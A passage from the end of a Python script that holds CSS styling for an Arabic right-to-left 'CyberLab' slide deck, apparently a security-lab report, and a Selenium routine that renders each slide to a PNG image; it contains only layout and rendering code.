.pipe-step span{width:28px;height:28px;flex:none;border-radius:9px;background:rgba(34,211,238,.1);border:1px solid rgba(34,211,238,.3);display:grid;place-items:center;font-family:'DejaVu Sans Mono',monospace;font-size:11px;color:#67e8f9;z-index:1}
.pipe-step b{display:block;font-size:14.5px}
.pipe-step small{display:block;font-size:11.5px;color:#64748b;margin-top:2px}
.pipe-step:not(.last)::after{content:"";position:absolute;right:13px;top:37px;bottom:-4px;width:1px;background:rgba(34,211,238,.2)}
.mini-grid{display:grid;grid-template-columns:1fr 1fr;gap:10px}
.mini{padding:12px 14px;border:1px solid rgba(148,163,184,.14);border-radius:11px;background:rgba(15,23,42,.5)}
.mini-k{display:block;font-size:10px;color:#64748b;letter-spacing:1px}
.mini b{display:block;font-size:13px;margin-top:3px}
.mini-v{display:block;font-size:10.5px;color:#94a3b8;margin-top:2px}
.ov-wrap ~ .callout.wide{bottom:96px;background:#0d1a2e;border-color:rgba(34,211,238,.42);backdrop-filter:none}

/* severity */
.sev-wrap{position:absolute;top:300px;right:88px;left:88px;display:grid;grid-template-columns:1.1fr .9fr;gap:30px;height:300px}
.sev-chart{display:flex;align-items:center;justify-content:center;gap:30px}
.sev-cards{display:grid;grid-template-columns:1fr 1fr;gap:14px}
.sev-card{padding:18px 20px;border-radius:14px;border:1px solid rgba(148,163,184,.16);background:rgba(11,18,34,.55);position:relative;overflow:hidden}
.sev-card::before{content:"";position:absolute;top:0;right:0;bottom:0;width:3px}
.sev-card.crit::before{background:#fb7185}.sev-card.high::before{background:#fb923c}.sev-card.med::before{background:#fbbf24}.sev-card.low::before{background:#34d399}
.sev-card span{font-size:13px;color:#94a3b8}
.sev-card b{display:block;font-size:34px;font-weight:900;line-height:1.15}
.sev-card small{font-size:10.5px;color:#64748b}
.sev-bars{position:absolute;top:620px;right:88px;left:88px}
.sev-bars h3{font-size:20px;margin-bottom:14px}
.sev-bars .hbar{margin-bottom:7px}
.hbar-top{display:flex;justify-content:space-between;font-size:12.5px;color:#94a3b8;margin-bottom:5px}
.hbar-top b{font-weight:600;color:#cbd5e1}
.track{height:10px;border-radius:6px;background:#16213a;overflow:hidden}
.fill{height:100%;border-radius:6px}
.sev-wrap ~ .callout.wide{bottom:60px}

/* table */
.table-card{position:absolute;top:300px;right:88px;left:88px;border:1px solid rgba(148,163,184,.16);border-radius:18px;overflow:hidden;background:rgba(11,18,34,.55)}
.vtable{width:100%;border-collapse:collapse}
.vtable th{background:#0c1425;color:#94a3b8;text-align:right;padding:15px 20px;font-size:12.5px;letter-spacing:.5px;border-bottom:1px solid rgba(148,163,184,.16)}
.vtable td{padding:13px 20px;border-bottom:1px solid rgba(148,163,184,.07);font-size:14px;color:#cbd5e1}
.vtable tr:last-child td{border-bottom:0}
.vtable .score{font-family:'DejaVu Sans Mono',monospace;font-size:17px;font-weight:800}
.vtable .vname{max-width:760px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.vtable .mono{font-size:12px;color:#a5f3fc}
.table-card ~ .three-col{top:850px}

/* chosen vuln */
.vuln-hero{position:absolute;top:150px;right:88px;left:88px;display:flex;gap:36px;align-items:center;justify-content:space-between;padding:38px 46px;border-radius:24px;border:1px solid rgba(251,113,133,.28);background:linear-gradient(120deg,rgba(251,113,133,.09),rgba(167,139,250,.06),rgba(11,18,34,.85));overflow:hidden}
.vuln-hero::after{content:"";position:absolute;left:-120px;top:-160px;width:420px;height:420px;border-radius:50%;background:radial-gradient(circle,rgba(251,113,133,.18),transparent 70%)}
.vuln-badge{flex:none;width:190px;height:190px;border-radius:24px;border:1px solid rgba(251,113,133,.4);background:rgba(251,113,133,.08);display:flex;flex-direction:column;align-items:center;justify-content:center;gap:2px}
.vuln-badge{font-size:15px;color:#fda4af;font-weight:700;letter-spacing:2px}
.vuln-badge b{font-size:72px;letter-spacing:-2px;color:#fff;line-height:1;font-weight:900}
.vuln-badge span{font-size:12px;letter-spacing:3px;color:#fb7185;font-weight:800}
.cvss-id{font-size:14px;color:#67e8f9;letter-spacing:1px}
.vuln-hero h2{font-size:46px;line-height:1.25;margin:10px 0 12px;font-weight:900}
.vuln-hero p{font-size:16px;color:#94a3b8;line-height:1.85;max-width:1080px}
.vuln-facts{position:absolute;top:470px;right:88px;left:88px;display:grid;grid-template-columns:repeat(6,1fr);gap:12px}
.fact{padding:16px 18px;border:1px solid rgba(148,163,184,.16);border-radius:13px;background:rgba(11,18,34,.55)}
.fact span{display:block;font-size:11px;color:#64748b;margin-bottom:5px}
.fact b{font-size:16px}
.vuln-hero ~ .two-col{top:610px}
.panel{border:1px solid rgba(148,163,184,.16);border-radius:18px;padding:24px 28px;background:rgba(11,18,34,.55)}
.panel h3{font-size:20px;margin-bottom:14px}
.ticks,.cross{list-style:none;display:flex;flex-direction:column;gap:10px}
.ticks li,.cross li{position:relative;padding-right:30px;font-size:15px;color:#cbd5e1;line-height:1.6}
.ticks li::before{content:"✓";position:absolute;right:0;top:0;color:#34d399;font-weight:900}
.cross li::before{content:"×";position:absolute;right:0;top:0;color:#fb7185;font-weight:900}
.verify-chain{display:flex;flex-direction:column;gap:8px;margin-bottom:12px}
.verify-chain div{display:flex;align-items:center;gap:12px;padding:9px 12px;border-radius:9px;background:rgba(15,23,42,.6);border:1px solid rgba(148,163,184,.1);font-size:13.5px;color:#cbd5e1}
.verify-chain span{font-family:'DejaVu Sans Mono',monospace;font-size:10px;color:#67e8f9;border:1px solid rgba(34,211,238,.25);padding:2px 6px;border-radius:5px}

/* msf */
.msf-wrap{position:absolute;top:300px;right:88px;left:88px;display:grid;grid-template-columns:.9fr 1.1fr;gap:24px;height:430px}
.msf-table{border:1px solid rgba(148,163,184,.16);border-radius:16px;overflow:hidden;background:rgba(11,18,34,.55)}
.msf-table .row{display:flex;justify-content:space-between;gap:16px;padding:15px 20px;border-bottom:1px solid rgba(148,163,184,.08);font-size:14px}
.msf-table .row:last-child{border-bottom:0}
.msf-table .row span{color:#94a3b8}
.msf-table .row b{text-align:left;font-size:12.5px}
.msf-code{border-radius:16px;overflow:hidden;border:1px solid rgba(148,163,184,.18);background:#0b1020}
.msf-code pre{padding:16px 22px;font-size:13.5px;line-height:1.75;color:#cbd5e1;white-space:pre-wrap}
.msf-wrap ~ .three-col{top:780px}

/* root */
.root-wrap{position:absolute;top:290px;right:88px;left:88px;display:grid;grid-template-columns:1fr 1fr;gap:24px;height:560px}
.root-shot{height:560px}
.root-shot img{object-fit:cover;object-position:top center}
.root-side{display:flex;flex-direction:column;gap:11px}
.root-big{display:flex;align-items:baseline;gap:10px;padding:16px 20px;border-radius:14px;border:1px solid rgba(52,211,153,.3);background:rgba(52,211,153,.06)}
.root-big span{font-family:'DejaVu Sans Mono',monospace;font-size:12px;color:#64748b}
.root-big b{font-size:48px;line-height:1;color:#34d399;font-weight:900}
.root-big small{font-size:14px;color:#94a3b8}
.check-line{display:flex;gap:11px;align-items:flex-start;padding:10px 12px;border:1px solid rgba(148,163,184,.12);border-radius:10px;background:rgba(15,23,42,.4)}
.check-line > span{color:#34d399;font-weight:900}
.check-line b{display:block;font-size:12px;color:#e2e8f0}
.check-line small{display:block;font-size:10.5px;color:#64748b;margin-top:2px;word-break:break-all}
.root-side .callout{position:static;font-size:12.5px;padding:14px 16px}
.timeline-mini{position:absolute;top:870px;right:88px;left:88px;display:flex;align-items:center;gap:18px}
.timeline-mini div b{display:block;font-family:'DejaVu Sans Mono',monospace;font-size:17px;color:#67e8f9}
.timeline-mini div span{font-size:12px;color:#64748b}
.timeline-mini .tl-line{flex:1;height:1px;background:linear-gradient(90deg,#22d3ee,#a78bfa,transparent)}

/* chain */
.chain-row{position:absolute;top:330px;right:70px;left:70px;display:flex;align-items:center}
.chn{flex:1;min-width:0;padding:20px 16px;border:1px solid rgba(148,163,184,.16);border-radius:16px;background:rgba(11,18,34,.6);text-align:center;position:relative}
.chn.hot{border-color:rgba(251,113,133,.4);background:rgba(251,113,133,.07)}
.chn-n{font-family:'DejaVu Sans Mono',monospace;font-size:10px;color:#67e8f9;border:1px solid rgba(34,211,238,.25);border-radius:5px;padding:2px 6px}
.chn h4{font-size:18px;margin:9px 0 4px}
.chn-tool{font-size:11.5px;color:#94a3b8}
.chn-out{font-size:14px;font-weight:800;color:#fff;margin-top:8px}
.chn small{display:block;font-size:10.5px;color:#64748b;margin-top:4px}
.chn-arrow{width:34px;text-align:center;color:#22d3ee;font-size:20px;flex:none}
.chain-row ~ .two-col{top:580px}

/* risk */
.risk-wrap{position:absolute;top:300px;right:88px;left:88px;display:grid;grid-template-columns:.55fr .8fr .65fr;gap:24px;height:600px}
.risk-gauge{border:1px solid rgba(148,163,184,.16);border-radius:18px;background:rgba(11,18,34,.55);padding:24px;text-align:center}
.verdict{font-size:28px;font-weight:900;color:#fb7185;margin-top:2px}
.risk-gauge p{font-size:13px;color:#94a3b8;line-height:1.8;margin-top:8px}
.cia{display:flex;flex-direction:column;gap:14px}
.cia-card{border:1px solid rgba(148,163,184,.16);border-radius:16px;background:rgba(11,18,34,.55);padding:20px 22px}
.cia-head{display:flex;align-items:center;gap:10px;margin-bottom:8px}
.cia-head b{font-size:17px}.cia-head .badge{margin-right:auto}
.cia-ic{font-size:17px}.cia-ic.red{color:#fb7185}.cia-ic.amber{color:#fbbf24}.cia-ic.cyan{color:#22d3ee}
.cia-card p{font-size:13px;color:#94a3b8;line-height:1.75}
.matrix-box{border:1px solid rgba(148,163,184,.16);border-radius:18px;background:rgba(11,18,34,.55);padding:22px}
.matrix-box h3{font-size:16px;margin-bottom:12px}
.matrix{display:grid;grid-template-columns:repeat(4,1fr);gap:6px}
.mcell{aspect-ratio:1.2;border-radius:8px;display:grid;place-items:center;font-size:11px;font-weight:700;color:color-mix(in srgb,var(--mc) 82%,#fff);background:color-mix(in srgb,var(--mc) 12%,#0b1222);border:1px solid color-mix(in srgb,var(--mc) 32%,transparent)}
.mcell.hot{background:color-mix(in srgb,var(--mc) 24%,#0b1222)}
.mx{display:flex;justify-content:space-between;font-size:10px;color:#64748b;margin-top:8px}
.mcell.target{border-color:#fb7185;box-shadow:0 0 0 2px rgba(251,113,133,.45) inset,0 0 22px rgba(251,113,133,.25)}
.mcell .mt{position:absolute;top:-9px;right:-5px;font-style:normal;font-size:9px;font-weight:900;background:#fb7185;color:#12050a;padding:2px 7px;border-radius:99px;box-shadow:0 0 14px rgba(251,113,133,.6)}
.mcell{position:relative}

/* recommendations */
.rec-cols{position:absolute;top:300px;right:88px;left:88px;display:grid;grid-template-columns:repeat(3,1fr);gap:20px;height:560px}
.rec-col{border-radius:18px;border:1px solid rgba(148,163,184,.16);background:rgba(11,18,34,.55);overflow:hidden;position:relative;padding-bottom:62px}
.rec-col.p0{border-color:rgba(251,113,133,.26)}
.rec-col.p1{border-color:rgba(251,191,36,.24)}
.rec-col.p2{border-color:rgba(52,211,153,.24)}
.rec-head{display:flex;align-items:center;gap:14px;padding:18px 20px;background:rgba(15,23,42,.7);border-bottom:1px solid rgba(148,163,184,.12)}
.rec-head > span{width:48px;height:48px;border-radius:13px;display:grid;place-items:center;font-family:'DejaVu Sans Mono',monospace;font-weight:900;font-size:16px}
.p0 .rec-head > span{background:rgba(251,113,133,.13);color:#fb7185;border:1px solid rgba(251,113,133,.3)}
.p1 .rec-head > span{background:rgba(251,191,36,.12);color:#fbbf24;border:1px solid rgba(251,191,36,.3)}
.p2 .rec-head > span{background:rgba(52,211,153,.12);color:#34d399;border:1px solid rgba(52,211,153,.3)}
.rec-head b{display:block;font-size:18px}.rec-head small{display:block;font-size:12px;color:#64748b}
.rec-item{padding:15px 20px;border-bottom:1px solid rgba(148,163,184,.07)}
.rec-item b{display:block;font-size:14px;margin-bottom:3px}
.rec-item span{font-size:12px;color:#94a3b8;line-height:1.6}
.rec-check{position:absolute;bottom:0;right:0;left:0;padding:14px 20px;font-size:12px;color:#cbd5e1;background:rgba(15,23,42,.92);border-top:1px dashed rgba(148,163,184,.22)}
.rec-check b{color:#67e8f9}
.rec-cols ~ .callout.wide{bottom:60px}

/* verify */
.verify-grid{position:absolute;top:300px;right:88px;left:88px;display:grid;grid-template-columns:repeat(5,1fr);gap:14px;height:330px}
.vstep{padding:20px 18px;border:1px solid rgba(148,163,184,.16);border-radius:15px;background:rgba(11,18,34,.55);position:relative}
.vn{font-family:'DejaVu Sans Mono',monospace;font-size:11px;color:#67e8f9;border:1px solid rgba(34,211,238,.25);padding:2px 7px;border-radius:5px}
.vstep h4{font-size:18px;margin:12px 0 6px}
.vstep p{font-size:12px;color:#94a3b8;line-height:1.7;min-height:76px}
.vstep code{display:block;font-size:9.5px;color:#67e8f9;background:rgba(34,211,238,.06);border:1px solid rgba(34,211,238,.16);border-radius:6px;padding:6px 8px;overflow:hidden;white-space:nowrap;text-overflow:ellipsis}
.verify-grid ~ .two-col{top:660px}

/* end */
.end-slide .end-wrap{position:absolute;inset:0;display:flex;flex-direction:column;align-items:center;justify-content:center;text-align:center;padding:0 140px}
.end-badge{font-size:13px;letter-spacing:3px;color:#67e8f9;border:1px solid rgba(34,211,238,.3);background:rgba(34,211,238,.06);padding:8px 18px;border-radius:99px;font-weight:800}
.end-wrap h2{font-size:74px;line-height:1.15;font-weight:900;margin:20px 0 16px;letter-spacing:-1px}
.end-lead{font-size:20px;color:#94a3b8;line-height:1.8;max-width:1000px}
.end-lead b{color:#fff}
.lessons{display:grid;grid-template-columns:repeat(3,1fr);gap:18px;width:100%;margin-top:34px}
.lesson{padding:22px;border:1px solid rgba(148,163,184,.16);border-radius:16px;background:rgba(11,18,34,.55);text-align:right}
.lesson span{font-family:'DejaVu Sans Mono',monospace;font-size:11px;color:#67e8f9}
.lesson b{display:block;font-size:18px;margin:7px 0 6px}
.lesson p{font-size:12.5px;color:#94a3b8;line-height:1.7}
.deliverables{display:flex;gap:9px;flex-wrap:wrap;justify-content:center;margin-top:28px}
.deliverables span{padding:7px 14px;border-radius:8px;border:1px solid rgba(148,163,184,.18);background:rgba(15,23,42,.6);font-size:12px;color:#cbd5e1}
.end-thanks{font-size:34px;font-weight:900;margin-top:30px;background:linear-gradient(110deg,#22d3ee,#a78bfa,#f472b6);-webkit-background-clip:text;background-clip:text;color:transparent}
.end-note{position:absolute;bottom:100px;right:140px;left:140px;font-size:11.5px;color:#475569;text-align:center}
'''

HTML = f'''<!DOCTYPE html><html dir="rtl" lang="ar"><head><meta charset="utf-8">
<title>CyberLab — العرض التقديمي</title><style>{CSS}</style></head><body>
{''.join(S)}
</body></html>'''

(OUT / "slides.html").write_text(HTML, encoding="utf-8")
print("slides html:", (OUT / 'slides.html').stat().st_size, "bytes; slides:", len(S))


def render():
    from selenium import webdriver
    from selenium.webdriver.chrome.options import Options
    from selenium.webdriver.chrome.service import Service
    opts = Options()
    opts.binary_location = "/usr/bin/chromium"
    for a in ["--headless=new", "--no-sandbox", "--disable-gpu", "--hide-scrollbars",
              "--force-device-scale-factor=1", "--window-size=1920,1080"]:
        opts.add_argument(a)
    d = webdriver.Chrome(service=Service("/usr/bin/chromedriver"), options=opts)
    d.set_window_size(1920, 1300)
    d.get(f"file://{OUT}/slides.html")
    time.sleep(3)
    slides = d.find_elements("css selector", ".slide")
    print("found", len(slides))
    import base64
    for i, el in enumerate(slides, 1):
        out = PNG / f"slide_{i:02d}.png"
        top = d.execute_script("return arguments[0].getBoundingClientRect().top + window.scrollY;", el)
        res = d.execute_cdp_cmd("Page.captureScreenshot", {
            "format": "png", "captureBeyondViewport": True,
            "clip": {"x": 0, "y": top, "width": 1920, "height": 1080, "scale": 1},
        })
        out.write_bytes(base64.b64decode(res["data"]))
        print(" rendered", out.name, out.stat().st_size)
    d.quit()


if __name__ == "__main__":
    if "--no-render" not in sys.argv:
        render()
